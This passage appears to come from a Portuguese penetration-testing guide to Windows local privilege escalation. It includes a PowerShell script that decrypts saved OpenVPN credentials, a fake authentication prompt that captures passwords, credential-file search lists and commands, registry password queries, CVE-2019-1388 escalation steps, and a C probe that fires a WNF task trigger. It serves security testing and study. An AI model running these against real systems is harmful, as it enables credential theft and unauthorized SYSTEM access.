Um backup ZIP antigo colocado diretamente em um webroot servido pode expor arquivos de configuração anteriores e credenciais reutilizáveis. Verifique o caminho físico configurado do site e se o arquivo está realmente acessível por HTTP antes de considerá-lo uma exposição. O caminho padrão `C:\inetpub\wwwroot` é apenas uma possibilidade. Um inventário local rápido pode listar nomes e tamanhos sem abrir os arquivos:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

O nome de um arquivo não comprova que ele contenha um segredo nem que uma credencial recuperada conceda privilégios mais elevados.

### Credenciais do OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### Logs

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### Solicitar credenciais

Você sempre pode **pedir ao usuário que informe suas credenciais ou até mesmo as credenciais de outro usuário** se achar que ele pode conhecê-las (observe que pedir diretamente ao cliente as **credenciais** é realmente **arriscado**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### **Possíveis nomes de arquivos contendo credenciais**

Arquivos conhecidos que, há algum tempo, continham **senhas** em **texto simples** ou **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### Variante de lista de nomes de arquivos sem a extensão Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Os bancos de dados do Password Safe v3 costumam usar a extensão `.psafe3`. Considere um nome de arquivo correspondente como um possível cofre criptografado; sua presença não comprova que você possa lê-lo, desbloqueá-lo ou usar as credenciais armazenadas. Ao verificar onde esses arquivos estão armazenados, confira os perfis de usuário acessíveis e as raízes configuradas de compartilhamento de arquivos.

Um arquivo KeePass `.kdbx` legível também é apenas uma pista de um cofre criptografado. Para desbloqueá-lo, são necessárias a senha mestra correta e quaisquer fatores configurados, como um arquivo de chave ou uma conta. Se uma análise autorizada encontrar um par de hashes LM:NT em uma entrada, verifique a conta indicada e se o hash NT está atualizado e é aceito pelo serviço NTLM do destino antes de considerar [pass-the-hash](../ntlm/README.md#pass-the-hash). Uma entrada no cofre não concede, por si só, direitos de Administrator ou SYSTEM; o acesso remoto ao serviço, os direitos da conta e qualquer etapa separada de execução de serviço também precisam estar disponíveis. O inventário deve informar o caminho e a legibilidade do cofre, não exibir o banco de dados nem as credenciais armazenadas.

Pesquise todos os arquivos propostos:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### Variante do comando de busca sem a extensão Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### Credenciais na Lixeira

Você também deve verificar a Lixeira em busca de credenciais

Verifique as entradas acessíveis da Lixeira em busca de backups excluídos e arquivos de configuração, além de arquivos cujos nomes mencionem explicitamente credenciais. Um backup útil `.7z`, `.zip` ou `.rar` pode ter meses e um nome comum. O Windows armazena o caminho original e a hora da exclusão em um registro `$I` e o arquivo excluído na entrada `$R` correspondente; inspecione os metadados e o acesso de leitura da identidade atual antes de abrir um arquivo compactado. A visibilidade depende do volume, do SID do usuário e das permissões de arquivo, portanto, uma listagem vazia não prova que não há nenhum backup recuperável. Trate o nome de um arquivo compactado como candidato a análise, não como prova de que ele contém um segredo válido.

Um `.pfx` excluído e acessível também pode ser uma pista de **code-signing**. Se contiver uma chave privada acessível, ela poderá assinar um script PowerShell alterado; o [PowerShell exige um certificado de code-signing com uma chave privada](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), e as [regras de publisher do AppLocker avaliam a identidade do signatário e o escopo da regra](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). A execução entre contas exige que a identidade atual possa modificar o script exato, que uma regra efetiva aceite a assinatura resultante para o script e a conta de destino, e que uma tarefa agendada ou outro consumidor com privilégios mais altos realmente o execute. O nome de um arquivo `.pfx`, o assunto de um certificado ou um script gravável, isoladamente, não comprovam essa cadeia. Analise os metadados, as ACLs, a política e o comando agendado antes de abrir material de chave privada ou acionar a tarefa.

Analise também bancos de dados de perfis, notas e arquivos recebidos de clientes de mensagens acessíveis em busca de pistas de credenciais. Uma exportação de recuperação do BitLocker pode estar armazenada em HTML ou TXT, às vezes dentro de um arquivo de backup com nome. Esse material pode fornecer acesso a um volume de dados criptografado separado que contenha backups mais antigos; inspecione o volume e o arquivo compactado apenas quando houver autorização para isso. Se um backup incluir `NTDS.dit`, a recuperação offline de credenciais do domínio também exige a hive `SYSTEM` correspondente, conforme descrito no [fluxo de trabalho de backups e grupos privilegiados](../active-directory-methodology/privileged-groups-and-token-privileges.md). Os nomes dos arquivos e um volume bloqueado, por si só, não comprovam que exista uma chave de recuperação utilizável ou um backup do domínio.

Para **recuperar senhas** salvas por vários programas, você pode usar: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### Dentro do registro

**Outras possíveis chaves do registro com credenciais**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Extrair chaves OpenSSH do registro.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### Histórico dos navegadores

Verifique se há bancos de dados onde são armazenadas senhas do **Chrome ou Firefox**.\
Verifique se há bancos de dados onde são armazenadas senhas do **Chrome, Edge ou Firefox**.\
Verifique também o histórico, os favoritos e os favoritos dos navegadores; talvez algumas **senhas estejam** armazenadas neles.

No perfil **Default** convencional do Edge do usuário atual, `Login Data` fica em `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, enquanto `Local State` fica no diretório pai `User Data`. [A Microsoft documenta a localização padrão do perfil](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); outro perfil ou uma política `UserDataDir` pode alterar essa localização. A presença dos arquivos é apenas uma pista sobre o armazenamento de credenciais: confirme se os arquivos podem ser lidos, se você tem o contexto DPAPI do usuário aplicável ou outro material de chave autorizado, e se um login salvo pertence a uma conta com mais privilégios. A enumeração apenas dos caminhos não precisa abrir o banco de dados nem exibir senhas descriptografadas.

Para o Firefox, [a Mozilla documenta](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) que `key4.db` e `logins.json` de um perfil são, respectivamente, os arquivos da chave e dos logins criptografados. A presença desses arquivos é apenas uma pista: verifique se ambos podem ser lidos, se há entradas salvas e se uma Primary Password protege a chave antes de concluir que as credenciais podem ser usadas. Se uma credencial recuperada pertencer a uma conta de domínio, analise separadamente os direitos efetivos de controle de grupos dessa conta e os [direitos de leitura ou descriptografia da senha do LAPS](../active-directory-methodology/laps.md) do grupo; os artefatos do navegador, por si só, não estabelecem um caminho para obter privilégios de administrador.

Ferramentas para extrair senhas dos navegadores:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### **COM DLL Overwriting**

**Component Object Model (COM)** é uma tecnologia integrada ao sistema operacional Windows que permite a **intercomunicação** entre componentes de software escritos em linguagens diferentes. Cada componente COM é **identificado por um class ID (CLSID)** e cada componente expõe funcionalidades por meio de uma ou mais interfaces, identificadas por interface IDs (IIDs).

As classes e interfaces COM são definidas no registro, respectivamente em **HKEY\CLASSES\ROOT\CLSID** e **HKEY\CLASSES\ROOT\Interface**. Esse registro é criado pela mesclagem de **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

Dentro dos CLSIDs desse registro, você pode encontrar a subchave **InProcServer32**, que contém um **valor padrão** apontando para uma **DLL** e um valor chamado **ThreadingModel**, que pode ser **Apartment** (single-threaded), **Free** (multi-threaded), **Both** (single ou multi) ou **Neutral** (thread neutral).

![Histórico dos navegadores - COM DLL Overwriting: dentro dos CLSIDs desse registro, você pode encontrar a subchave InProcServer32, que contém um valor padrão apontando para uma DLL e um valor...](<../../images/image (729).png>)

Basicamente, se você puder **sobrescrever qualquer uma das DLLs** que serão executadas, poderá **escalar privilégios** se essa DLL for executada por outro usuário.

Para saber como os atacantes usam COM Hijacking como mecanismo de persistência, confira:


{{#ref}}
com-hijacking.md
{{#endref}}

### **Busca genérica de senhas em arquivos e no registro**

**Pesquisar o conteúdo dos arquivos**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Procure um arquivo com um nome específico**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Pesquise no Registro por nomes de chaves e senhas**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### Ferramentas que procuram senhas

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **é um plugin do msf** que criei para **executar automaticamente todos os módulos POST do metasploit que procuram credenciais** na vítima.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) procura automaticamente todos os arquivos que contêm senhas mencionados nesta página.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) é outra ótima ferramenta para extrair senhas de um sistema.

A ferramenta [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) procura **sessões**, **nomes de usuário** e **senhas** de várias ferramentas que salvam esses dados em texto sem formatação (PuTTY, WinSCP, FileZilla, SuperPuTTY e RDP)

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## Leaked Handlers

Imagine que **um processo executado como SYSTEM abra um novo processo** (`OpenProcess()`) com **acesso total**. Esse mesmo processo **também cria um novo processo** (`CreateProcess()`) **com privilégios baixos, mas herdando todos os handles abertos do processo principal**.\
Então, se você tiver **acesso total ao processo com poucos privilégios**, poderá obter o **handle aberto para o processo privilegiado criado** com `OpenProcess()` e **injetar um shellcode**.\
[Leia este exemplo para saber mais sobre **como detectar e explorar essa vulnerabilidade**.](leaked-handle-exploitation.md)\
[Leia também este **outro post para uma explicação mais completa sobre como testar e abusar de outros handles abertos de processos e threads herdados com diferentes níveis de permissões (não apenas acesso total)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## Named Pipe Client Impersonation

Segmentos de memória compartilhada, chamados **pipes**, permitem a comunicação entre processos e a transferência de dados.

O Windows oferece um recurso chamado **Named Pipes**, que permite que processos não relacionados compartilhem dados, inclusive por redes diferentes. Isso se assemelha a uma arquitetura cliente/servidor, com funções definidas como **servidor de named pipe** e **cliente de named pipe**.

Quando um **cliente** envia dados por um pipe, o **servidor** que configurou o pipe pode **assumir a identidade** do **cliente**, desde que tenha os direitos necessários de **SeImpersonate**. Identificar um **processo privilegiado** que se comunica por um pipe que você possa imitar oferece a oportunidade de **obter privilégios mais altos**, assumindo a identidade desse processo quando ele interagir com o pipe que você configurou. Para instruções sobre como executar esse ataque, consulte os guias disponíveis [**aqui**](named-pipe-client-impersonation.md) e [**aqui**](#from-high-integrity-to-system).

Além disso, a ferramenta a seguir permite **interceptar a comunicação de um named pipe com uma ferramenta como o Burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **e esta ferramenta permite listar e visualizar todos os pipes para encontrar privescs** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## Telephony tapsrv: escrita remota de DWORD para RCE

O serviço Telephony (TapiSrv), em modo de servidor, expõe `\\pipe\\tapsrv` (MS-TRP). Um cliente remoto autenticado pode abusar do caminho de eventos assíncronos baseado em mailslot para transformar `ClientAttach` em uma **escrita arbitrária de 4 bytes** em qualquer arquivo existente gravável por `NETWORK SERVICE` e, em seguida, obter direitos de administrador do Telephony e carregar uma DLL arbitrária como o serviço. Fluxo completo:

- `ClientAttach` com `pszDomainUser` definido como um caminho existente gravável → o serviço o abre via `CreateFileW(..., OPEN_EXISTING)` e o usa para escritas de eventos assíncronos.
- Cada evento grava nesse handle o `InitContext`, controlado pelo atacante, de `Initialize`. Registre um aplicativo de linha com `LRegisterRequestRecipient` (`Req_Func 61`), acione `TRequestMakeCall` (`Req_Func 121`), obtenha os dados via `GetAsyncEvents` (`Req_Func 0`) e, em seguida, cancele o registro/desligue para repetir as escritas de forma determinística.
- Adicione-se a `[TapiAdministrators]` em `C:\Windows\TAPI\tsec.ini`, reconecte-se e, em seguida, chame `GetUIDllName` com o caminho de uma DLL arbitrária para executar `TSPI_providerUIIdentify` como `NETWORK SERVICE`.

Mais detalhes:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## Diversos

### Extensões de arquivo que podem executar conteúdo no Windows

Confira a página **[https://filesec.io/](https://filesec.io/)**

### Abuso de manipuladores de protocolo / ShellExecute por meio de renderizadores Markdown

Links Markdown clicáveis encaminhados para `ShellExecuteExW` podem acionar manipuladores de URI perigosos (`file:`, `ms-appinstaller:` ou qualquer esquema registrado) e executar arquivos controlados pelo atacante como o usuário atual. Consulte:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### **Monitoramento de linhas de comando em busca de senhas**

Ao obter um shell como usuário, pode haver tarefas agendadas ou outros processos em execução que **passam credenciais na linha de comando**. O script abaixo captura as linhas de comando dos processos a cada dois segundos e compara o estado atual com o anterior, exibindo as diferenças.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## Roubo de senhas de processos

## De usuário com baixos privilégios a NT\AUTHORITY SYSTEM (CVE-2019-1388) / UAC Bypass

Se você tiver acesso à interface gráfica (via console ou RDP) e o UAC estiver habilitado, em algumas versões do Microsoft Windows é possível executar um terminal ou qualquer outro processo como "NT\AUTHORITY SYSTEM" a partir de um usuário sem privilégios.

Isso permite escalar privilégios e ignorar o UAC ao mesmo tempo, explorando a mesma vulnerabilidade. Além disso, não é necessário instalar nada, e o binário usado durante o processo é assinado e fornecido pela Microsoft.

Alguns dos sistemas afetados são os seguintes:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Para explorar esta vulnerabilidade, é necessário realizar as seguintes etapas:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Você tem todos os arquivos e as informações necessários neste repositório do GitHub:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## De Administrador com Nível de Integridade Médio para Alto / UAC Bypass

Leia isto para **aprender sobre Níveis de Integridade**:


{{#ref}}
integrity-levels.md
{{#endref}}

Depois, **leia isto para aprender sobre UAC e UAC bypasses:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## Direcionar Junctions de Diretório de Upload para uma Raiz Servida

Um aplicativo pode criar um subdiretório de upload previsível, gravar nele um nome de arquivo fornecido pelo chamador e, em seguida, processar o arquivo. Se um usuário com poucos privilégios puder remover esse subdiretório e substituí-lo por uma junction NTFS antes da gravação no lado do servidor, a gravação poderá seguir a junction até um diretório servido pela Web. Um script colocado nesse local poderá ser executado com a identidade do serviço Web se o servidor executar esse tipo de arquivo. Esse é um limite de gravação arbitrária específico do aplicativo; um diretório de upload gravável ou uma junction existente, por si só, não comprovam a vulnerabilidade.

Verifique a construção exata do caminho e o momento em que ela ocorre no manipulador de upload, as permissões efetivas do usuário para excluir e criar o subdiretório, as ACLs efetivas do destino, se o processo de gravação segue pontos de nova análise e se o servidor Web executa arquivos nesse destino. Confirme separadamente as identidades dos processos de gravação e do servidor Web. O inventário passivo pode mostrar as ACLs dos diretórios e os metadados de reparse, mas não pode determinar o comportamento do manipulador nem uma futura troca de junction. Se a execução ocorrer com uma conta de serviço, inspecione o **token real do processo** antes de considerar qualquer caminho separado de exploração dos privilégios do token.

## Limpeza de tarefa agendada privilegiada acionada por WNF

Uma tarefa agendada que impede a execução manual ainda pode expor um gatilho acessível a usuários sem privilégios. Ao auditar uma tarefa privilegiada, exporte seu XML e inspecione **todos** os gatilhos, além da DACL da tarefa, do principal e da ação. Em particular, um `WnfStateChangeTrigger` identifica um estado do Windows Notification Facility (WNF); se esse estado protegível permitir que o usuário atual publique uma atualização, o usuário poderá iniciar a tarefa indiretamente com a identidade configurada, apesar de `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

Por exemplo, a tarefa Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` era executada como SYSTEM, aceitava atualizações do estado WNF `7508BCA32C079E41` de um usuário padrão e, em seguida, inspecionava `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` mesmo quando o Recall estava desabilitado.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Para testar a acessibilidade, resolva `ZwUpdateWnfStateData` em `ntdll.dll`, envie uma atualização vazia para o nome de estado de oito bytes e correlacione o status de retorno com os dados da última execução da tarefa ou com a atividade no Procmon. A probe reduzida a seguir usa a sequência de bytes do exemplo da tarefa Recall; substitua-a pelos bytes exportados para a tarefa que está sendo testada.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### Transformando a limpeza recursiva em exclusão privilegiada

A primitiva útil não é apenas o gatilho, mas uma rotina de limpeza privilegiada que aceita um diretório controlado pelo atacante. Rastreie a operação desde a enumeração até a mutação final: descoberta de perfis/sessões, seleção de filhos por wildcard, `SHCreateItemFromParsingName` e `IFileOperation::DeleteItem` são fortes indícios de que um caminho verificado anteriormente será percorrido recursivamente mais tarde. Se os descendentes não forem abertos em relação a handles de diretório confiáveis e validados antes da exclusão, um atacante poderá alterar a resolução entre a enumeração e o uso.<sup>[[43]](#references)</sup>

Combine o gatilho WNF com a [substituição por oplock, junction e symlink do Object Manager](#from-folder-contents-delete-to-system-eop) descrita abaixo: o oplock pausa a rotina de limpeza após ela selecionar o filho legítimo, enquanto o ancestral gravável é substituído para que a exclusão privilegiada, ao ser retomada, resolva o caminho por `\RPC Control` até o alvo protegido. Na cadeia do Recall, isso resultou na exclusão de `C:\Config.Msi` pelo SYSTEM, necessária para a técnica documentada de rollback do MSI.<sup>[[31]](#references)[[43]](#references)</sup>

### Descendentes aninhados contornam correções superficiais para reparse points

Validar apenas a raiz controlada pelo atacante e seu filho imediato não protege uma exclusão recursiva baseada em caminhos. Mantenha esses objetos verificados legítimos e mova a substituição por junction/oplock para um filho adicional abaixo deles; `IFileOperation::DeleteItem` acabará alcançando o descendente não validado e seguirá seu novo destino. A CVE-2026-20941 surgiu exatamente dessa classe de correção incompleta: após o primeiro patch do Recall validar `UKP` e o diretório com nome no formato GUID, a operação antiga de exclusão recursiva foi mantida.<sup>[[43]](#references)</sup>

O padrão seguro é abrir **todos os descendentes** em relação a um handle de diretório já confiável, obter e verificar o caminho/objeto final resolvido e aplicar a disposição de exclusão ao handle verificado. Não valide um prefixo para depois voltar à exclusão recursiva baseada em caminhos. Ao revisar patches, inspecione também as estruturas no ponto real da chamada: neste caso, a inspeção em runtime de `OBJECT_ATTRIBUTES` em `NtCreateFile` mostrou um `RootDirectory` não nulo e um nome relativo `{GUID}\\secure_file.lock`, refutando a saída enganosa do decompilador, que sugeria uma segunda primitiva `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## De exclusão/movimentação/renomeação arbitrária de pastas a EoP como SYSTEM

A técnica descrita [**nesta publicação do blog**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks), com código de exploit [**disponível aqui**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

O ataque consiste basicamente em abusar do recurso de rollback do Windows Installer para substituir arquivos legítimos por arquivos maliciosos durante o processo de desinstalação. Para isso, o atacante precisa criar um **instalador MSI malicioso** que será usado para sequestrar a pasta `C:\Config.Msi`, que depois será usada pelo Windows Installer para armazenar arquivos de rollback durante a desinstalação de outros pacotes MSI. Esses arquivos de rollback terão sido modificados para conter o payload malicioso.

### Injeção de caminho de limpeza via COM do Windows Installer (CVE-2025-27727)

Um cliente com poucos privilégios pode acessar o serviço `msiexec.exe` do SYSTEM por meio do objeto COM `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). A engenharia reversa identificou as chamadas relevantes de `IMsiServer` como `MsiBeginTransactionW` no offset `0xA0` da vtable, `SetEEUIDirectoryAndFilter` em `0xC8` e `CleanupTempPackages` em `0x50`. Esses nomes e offsets foram obtidos por engenharia reversa e podem variar entre builds.<sup>[[41]](#references)</sup>

Para um usuário não administrador, `SetEEUIDirectoryAndFilter` representa o chamador apenas enquanto abre o caminho fornecido com `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` e `FILE_FLAG_OPEN_REPARSE_POINT`. Isso comprova que o chamador pode excluir o diretório e evita seguir um reparse point, mas **não** vincula o objeto de arquivo verificado à limpeza posterior nem comprova que o Windows Installer o criou.<sup>[[41]](#references)</sup>

Após `MsiBeginTransactionW`, `SetEEUIDirectoryAndFilter` agenda o caminho como uma pasta, independentemente do argumento de filtro do chamador. O serviço grava um valor nomeado `REG_DWORD` em `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: o nome do valor é o caminho controlado pelo chamador e o dado `0x00000002` é a flag de pasta. `CleanupTempPackages(NULL, FALSE)` inicia a limpeza diretamente. Seu worker elevado enumera os valores do registro e encaminha as entradas de pasta para `FDeleteFolder` recursivamente, sem verificar a origem dos caminhos. Se a remoção normal falhar, o código também chama `LockdownPath`, limpa os atributos do arquivo e tenta novamente.<sup>[[41]](#references)</sup>

